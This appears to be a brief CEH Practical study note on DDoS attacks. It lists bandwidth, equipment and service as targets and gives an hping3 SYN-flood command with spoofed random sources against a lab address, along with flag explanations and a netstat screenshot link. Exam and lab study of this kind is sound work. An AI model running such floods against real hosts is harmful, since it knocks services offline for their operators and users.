DDOS attack three items

- Bandwidth: bps
- Equipment: ppt
- Service: RPS

## Syn-flood

```bash
sudo hping3 --flood --rand-source -S -p 21 10.10.10.10
```

- `--flood` Massive packet processing
- `--rand-source` Random source end
- `-S` : SYN TCP

## netstat

[![](https://conflick0.github.io/CEH/ceh_practical/08_ddos/Untitled.png)](https://conflick0.github.io/CEH/ceh_practical/08_ddos/Untitled.png)